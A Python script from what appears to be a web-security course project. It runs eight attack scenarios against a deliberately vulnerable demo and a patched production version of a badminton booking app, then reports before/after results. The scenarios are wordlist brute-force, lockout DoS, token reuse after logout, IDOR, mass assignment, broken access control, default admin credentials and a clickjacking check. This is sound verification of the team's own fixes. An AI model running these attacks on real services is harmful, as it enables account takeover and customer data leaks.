#!/usr/bin/env python3
"""
BadmintonBooking - demo tấn công TRƯỚC / SAU khi vá (môn bảo mật web).

Chạy cùng một kịch bản tấn công lên hai hệ thống rồi in bảng so sánh:
  TRƯỚC: stack demo lỗ hổng (deploy/docker-compose.demo.yml), https://demo-badminton.quangvinh.me (API ở /api/v1)
  SAU:   production đã vá, https://api-badminton.quangvinh.me + https://badminton.quangvinh.me

Chạy trên VPS (để có "IP khác" cho lỗ hổng #2 bằng cách gọi thẳng backend trong mạng Docker):
    python3 deploy/attack_demo.py --env-file deploy/.env
    python3 deploy/attack_demo.py --env-file deploy/.env --only 4,5,6      # chỉ demo vài lỗ hổng

Biến trong --env-file (hoặc biến môi trường):
    STAFF_ADMIN_PASSWORD                         mật khẩu ADMIN production (để xác thực email khách test)
    CF_ACCESS_CLIENT_ID, CF_ACCESS_CLIENT_SECRET service token của Cloudflare Access chắn trước stack demo

Kết quả: bảng trên console + deploy/reports/attack_demo_<thời gian>.md. Chỉ dùng thư viện chuẩn của Python.
Trên production, script tạo vài khách test (email @resend.dev) và nhân viên tạm `attack-victim-<số>` rồi khóa lại.
"""
from __future__ import annotations

import argparse
import os
import random
import sys
import time
from dataclasses import dataclass, field
from datetime import datetime, timedelta
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from verify_prod import Http, DirectBackend, VN_TZ, data, iso, load_env, message, vn_now  # noqa: E402

LOCKED = "Too many failed login attempts"
# Danh sách mật khẩu phổ biến (rút gọn từ các wordlist công khai). Nạn nhân dùng "Password123".
WORDLIST = ["123456", "password", "12345678", "qwerty123", "abc12345", "iloveyou1", "admin123", "letmein1",
            "welcome1", "monkey123", "dragon12", "football1", "baseball1", "sunshine1", "princess1", "master123",
            "Password1", "Password123", "Qwerty123", "Abc@12345"]
VICTIM_PASSWORD = "Password123"


@dataclass
class Target:
    name: str
    api: Http
    fe: Http
    admin_user: str
    admin_password: str
    direct: DirectBackend | None
    admin_token: str | None = None
    customers: dict = field(default_factory=dict)
    suffix: str = field(default_factory=lambda: f"{int(time.time())}{random.randint(100, 999)}")


@dataclass
class Outcome:
    exploited: bool | None  # None: không chạy được kịch bản
    evidence: str


def ok(status: int) -> bool:
    return 200 <= status < 300


# ------------------------------------------------------------------ chuẩn bị dữ liệu
def login(t: Target, path: str, body: dict):
    """Đăng nhập hợp lệ của script. Rate limit theo IP (5 lần/phút) có thể đang chặn do kịch bản trước: chờ rồi thử lại."""
    for _ in range(3):
        st, payload, headers = t.api.call("POST", path, body)
        if st != 429 or LOCKED in message(payload):
            return st, payload
        wait = int(headers.get("retry-after", "60")) + 1
        print(f"   ({t.name}: rate limit đăng nhập đang chặn, chờ {wait}s)")
        time.sleep(wait)
    return st, payload


def admin_login(t: Target) -> str | None:
    if t.admin_token is None:
        st, body = login(t, "/api/v1/auth/login", {"username": t.admin_user, "password": t.admin_password})
        t.admin_token = (data(body) or {}).get("accessToken") if st == 200 else None
    return t.admin_token


def new_customer(t: Target, label: str, password: str) -> dict:
    """Đăng ký khách test, ADMIN xác thực email, rồi đăng nhập. Trả {email, phone, token, refresh, khachhangId}."""
    email = f"delivered+attack.{label}.{t.suffix}@resend.dev"
    phone = "09" + "".join(random.choice("0123456789") for _ in range(8))
    st, body, _ = t.api.call("POST", "/api/v1/customer/auth/register",
                             {"fullName": f"Khach {label.upper()} Demo", "email": email, "phoneNumber": phone, "password": password})
    account_id = (data(body) or {}).get("accountId")
    if not account_id or not admin_login(t):
        raise RuntimeError(f"{t.name}: không tạo được khách {label} ({st} {message(body)})")
    t.api.call("POST", f"/api/v1/admin/customer-accounts/{account_id}/verify-email", token=t.admin_token)
    st, body = login(t, "/api/v1/customer/auth/login", {"email": email, "password": password})
    d = data(body) or {}
    _, kh, _ = t.api.call("GET", f"/api/v1/khachhangs/by-phone/{phone}", token=t.admin_token)
    return {"email": email, "phone": phone, "password": password, "token": d.get("accessToken"), "refresh": d.get("refreshToken"),
            "khachhangId": (data(kh) or {}).get("id")}


def customers(t: Target) -> tuple[dict, dict]:
    """Hai khách A, B dùng chung cho mọi kịch bản (giới hạn đăng ký là 10 lần / 15 phút / IP).
    A dùng mật khẩu yếu "Password123" để làm nạn nhân brute-force."""
    if not t.customers:
        t.customers["a"] = new_customer(t, "a", VICTIM_PASSWORD)
        t.customers["b"] = new_customer(t, "b", f"Other-{t.suffix}x9")
    return t.customers["a"], t.customers["b"]


def book_any_court(t: Target, token: str, body_extra: dict | None = None) -> dict | None:
    _, body, _ = t.api.call("GET", "/api/v1/customer/courts", token=token)
    courts = [c for c in (data(body) or []) if c.get("status") == "SAN_SONG"]
    if not courts:
        return None
    day = vn_now().replace(minute=0, second=0) + timedelta(days=random.randint(3, 25))
    for _ in range(12):
        court = random.choice(courts)
        start = day.replace(hour=random.randint(6, 20))
        st, body, _ = t.api.call("POST", "/api/v1/customer/bookings",
                                 {"loaisanId": court["id"], "startTime": iso(start), "endTime": iso(start + timedelta(hours=1)),
                                  **(body_extra or {})}, token=token)
        if st == 201:
            return data(body)
    return None


def temp_staff(t: Target, password: str) -> tuple[str, str | None]:
    username = f"attack-victim-{t.suffix}"
    _, body, _ = t.api.call("POST", "/api/v1/admin/nhanviens", {"fullName": "Demo Victim", "username": username,
                                                               "password": password, "role": "THU_NGAN", "status": "ACTIVE"},
                            token=admin_login(t))
    return username, (data(body) or {}).get("id")


# ------------------------------------------------------------------ các kịch bản tấn công
def v1_brute_force(t: Target) -> Outcome:
    victim, _ = customers(t)
    codes = []
    for guess in WORDLIST:
        st, _, _ = t.api.call("POST", "/api/v1/customer/auth/login", {"email": victim["email"], "password": guess}, quiet=True)
        codes.append(st)
        if st == 200:
            return Outcome(True, f"đoán đúng '{guess}' sau {len(codes)} lần thử")
        if st == 429:
            return Outcome(False, f"bị chặn 429 ở lần thử thứ {len(codes)} {codes}")
    return Outcome(False, f"không đoán được sau {len(codes)} lần {codes[-5:]}")


def v2_lockout_dos(t: Target) -> Outcome:
    if t.direct is None:
        return Outcome(None, "cần chạy trên VPS có Docker (client IP khác)")
    password = f"Staff-{t.suffix}x9"
    username, staff_id = temp_staff(t, password)
    attempts = []
    for i in range(6):
        st, body, _ = t.api.call("POST", "/api/v1/auth/login", {"username": username, "password": f"wrong-{i}"}, quiet=True)
        attempts.append(st)
        if st == 429:
            break
    owner = t.direct.request("/api/v1/auth/login", {"username": username, "password": password})
    if staff_id:
        t.api.call("PATCH", f"/api/v1/admin/nhanviens/{staff_id}/status", {"status": "INACTIVE"}, token=admin_login(t))
    return Outcome(owner == 429, f"kẻ tấn công {attempts} -> chủ tài khoản đăng nhập từ IP khác: {owner}")


def v3_token_after_logout(t: Target) -> Outcome:
    _, b = customers(t)
    # Phiên đăng nhập riêng để đăng xuất, phiên chính của B vẫn dùng cho các kịch bản sau.
    _, body = login(t, "/api/v1/customer/auth/login", {"email": b["email"], "password": b["password"]})
    session = data(body) or {}
    t.api.call("POST", "/api/v1/auth/logout", {"refreshToken": session.get("refreshToken")})
    st, _, _ = t.api.call("GET", "/api/v1/customer/bookings", token=session.get("accessToken"))
    return Outcome(ok(st), f"đã logout, dùng lại access token cũ -> {st}")


def v4_idor(t: Target) -> Outcome:
    a, b = customers(t)
    booking = book_any_court(t, a["token"])
    if not booking:
        return Outcome(None, "không đặt được sân cho khách A")
    st, body, _ = t.api.call("GET", f"/api/v1/customer/bookings/{booking['lichdatId']}", token=b["token"])
    st2, body2, _ = t.api.call("POST", f"/api/v1/customer/bookings/{booking['lichdatId']}/cancel", {"reason": "IDOR"}, token=b["token"])
    return Outcome(ok(st) or ok(st2), f"B xem đơn của A -> {st}; B hủy đơn của A -> {st2} {(data(body2) or {}).get('status', '')}")


def v5_mass_assignment(t: Target) -> Outcome:
    a, b = customers(t)
    booking = book_any_court(t, b["token"], {"khachhangId": a["khachhangId"]})
    if not booking:
        return Outcome(None, "không đặt được sân")
    _, mine_a, _ = t.api.call("GET", "/api/v1/customer/bookings", token=a["token"])
    in_a = any(x.get("lichdatId") == booking["lichdatId"] for x in (data(mine_a) or []))
    return Outcome(in_a, f"B gửi khachhangId của A -> đơn {booking['lichdatCode']} {'nằm trong danh sách của A' if in_a else 'vẫn thuộc về B'}")


def v6_broken_access_control(t: Target) -> Outcome:
    _, c = customers(t)
    st, body, _ = t.api.call("GET", "/api/v1/khachhangs", token=c["token"])
    leaked = len(data(body) or []) if ok(st) else 0
    st2, _, _ = t.api.call("GET", f"/api/v1/reports/daily-revenue?date={vn_now():%Y-%m-%d}", token=c["token"])
    return Outcome(ok(st) or ok(st2), f"token khách: danh sách khách hàng -> {st} ({leaked} bản ghi, có SĐT/email); báo cáo doanh thu -> {st2}")


def v7_default_credentials(t: Target) -> Outcome:
    st, _ = login(t, "/api/v1/auth/login", {"username": "admin", "password": "admin123"})
    return Outcome(st == 200, f"đăng nhập admin / admin123 -> {st}")


def v8_clickjacking(t: Target) -> Outcome:
    # Chỉ chấm điểm phần chống nhúng iframe (clickjacking). Preflight CORS từ origin lạ được ghi lại để tham khảo nhưng
    # không tính: ở stack demo, Cloudflare Access chặn preflight (403 trang lỗi của Cloudflare) trước khi tới backend, và
    # API dùng Bearer token trong header + allowCredentials=false nên CORS "*" không đọc được dữ liệu của nạn nhân.
    evil = "https://evil.example.com"
    st, _, h = t.api.call("OPTIONS", "/api/v1/customer/bookings", headers={"Origin": evil, "Access-Control-Request-Method": "GET",
                                                                          "Access-Control-Request-Headers": "authorization"})
    acao = h.get("access-control-allow-origin")
    _, _, fh = t.fe.call("GET", "/")
    frame_protected = "frame-ancestors" in (fh.get("content-security-policy") or "") or bool(fh.get("x-frame-options"))
    return Outcome(not frame_protected,
                   f"FE chống nhúng iframe: {'có' if frame_protected else 'KHÔNG'} (tham khảo: preflight CORS từ {evil} -> {st}, ACAO={acao})")


SCENARIOS = {
    1: ("Brute-force mật khẩu đăng nhập (A07)", v1_brute_force),
    2: ("Lạm dụng khóa tài khoản để DoS chủ tài khoản (A07)", v2_lockout_dos),
    3: ("Access token còn dùng được sau khi đăng xuất (A07)", v3_token_after_logout),
    4: ("IDOR: xem / hủy đơn của khách khác (A01)", v4_idor),
    5: ("Mass assignment: đặt sân dưới tên người khác (A01/A08)", v5_mass_assignment),
    6: ("Token khách gọi API của nhân viên (A01)", v6_broken_access_control),
    7: ("Mật khẩu mặc định admin/admin123 (A07)", v7_default_credentials),
    8: ("Thiếu header chống clickjacking (A05)", v8_clickjacking),
}


def run(t: Target, number: int) -> Outcome:
    try:
        return SCENARIOS[number][1](t)
    except Exception as exc:  # một kịch bản lỗi không làm dừng cả buổi demo
        return Outcome(None, f"lỗi kịch bản: {exc}")


def cell(o: Outcome) -> str:
    if o.exploited is None:
        return "⚪ không chạy"
    return "🔴 KHAI THÁC ĐƯỢC" if o.exploited else "🟢 BỊ CHẶN"


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--before", default="https://demo-badminton.quangvinh.me", help="stack demo lỗ hổng (FE + /api)")
    parser.add_argument("--after-api", default="https://api-badminton.quangvinh.me")
    parser.add_argument("--after-fe", default="https://badminton.quangvinh.me")
    parser.add_argument("--env-file", default=None)
    parser.add_argument("--only", default="", help="vd: 1,4,8")
    parser.add_argument("--out-dir", default=str(Path(__file__).parent / "reports"))
    args = parser.parse_args()

    env = load_env(args.env_file)
    get = lambda k: os.environ.get(k) or env.get(k)  # noqa: E731
    after_password = get("ADMIN_PASSWORD") or get("STAFF_ADMIN_PASSWORD")
    if not after_password:
        print("Thiếu STAFF_ADMIN_PASSWORD (trong --env-file) cho production")
        return 2
    access = {}
    if get("CF_ACCESS_CLIENT_ID") and get("CF_ACCESS_CLIENT_SECRET"):
        access = {"CF-Access-Client-Id": get("CF_ACCESS_CLIENT_ID"), "CF-Access-Client-Secret": get("CF_ACCESS_CLIENT_SECRET")}

    log: list[str] = []
    here = Path(__file__).parent
    before = Target("TRƯỚC", AccessHttp(args.before, log, access), AccessHttp(args.before, log, access), "admin", "admin123",
                    DirectBackend.detect(here / "docker-compose.demo.yml", "demo-backend", "demo-nginx"))
    after = Target("SAU", Http(args.after_api, log), Http(args.after_fe, log), "admin", after_password,
                   DirectBackend.detect(here / "docker-compose.prod.yml"))

    st, body, _ = before.api.call("GET", "/api/v1/health")
    if st != 200:
        print(f"Không vào được stack demo {args.before} ({st}). Stack đã bật chưa? Service token Cloudflare Access đúng chưa?")
        return 2

    numbers = [int(x) for x in args.only.split(",") if x.strip()] or list(SCENARIOS)
    run_id = datetime.now(VN_TZ).strftime("%Y%m%d-%H%M%S")
    print(f"=== Demo tấn công TRƯỚC / SAU khi vá ({run_id}) ===\nTRƯỚC: {args.before}\nSAU:   {args.after_api}\n")
    rows = []
    for t in (before, after):
        try:
            customers(t)
        except Exception as exc:
            print(f"Không chuẩn bị được khách test trên {t.name}: {exc}")
            return 2
    for n in numbers:
        title = SCENARIOS[n][0]
        print(f"[#{n}] {title}")
        b = run(before, n)
        print(f"   TRƯỚC: {cell(b)}  {b.evidence}")
        a = run(after, n)
        print(f"   SAU:   {cell(a)}  {a.evidence}\n")
        rows.append((n, title, b, a))

    fixed = sum(1 for _, _, b, a in rows if b.exploited and a.exploited is False)
    print(f"=== {fixed}/{len(rows)} lỗ hổng: khai thác được ở bản TRƯỚC và bị chặn ở bản SAU ===")
    md = [f"# Demo tấn công TRƯỚC / SAU khi vá ({run_id})", "", f"- TRƯỚC (stack demo lỗ hổng): `{args.before}`",
          f"- SAU (production): `{args.after_api}`", f"- Kết quả: **{fixed}/{len(rows)}** lỗ hổng khai thác được ở bản TRƯỚC và bị chặn ở bản SAU", "",
          "| # | Lỗ hổng | TRƯỚC | Bằng chứng TRƯỚC | SAU | Bằng chứng SAU |", "|---|---|---|---|---|---|"]
    for n, title, b, a in rows:
        md.append(f"| {n} | {title} | {cell(b)} | {b.evidence.replace('|', '/')} | {cell(a)} | {a.evidence.replace('|', '/')} |")
    md += ["", "## Nhật ký request", "", "```"] + log + ["```", ""]
    out = Path(args.out_dir)
    out.mkdir(parents=True, exist_ok=True)
    (out / f"attack_demo_{run_id}.md").write_text("\n".join(md), encoding="utf-8")
    print(f"Báo cáo: {out / f'attack_demo_{run_id}.md'}")
    return 0 if fixed == len(rows) else 1


class AccessHttp(Http):
    """Http kèm header service token của Cloudflare Access (stack demo nằm sau Access)."""

    def __init__(self, base: str, log: list, access_headers: dict):
        super().__init__(base, log)
        self.access_headers = access_headers

    def call(self, method, path, body=None, token=None, headers=None, quiet=False):
        return super().call(method, path, body, token, {**self.access_headers, **(headers or {})}, quiet)


if __name__ == "__main__":
    sys.exit(main())
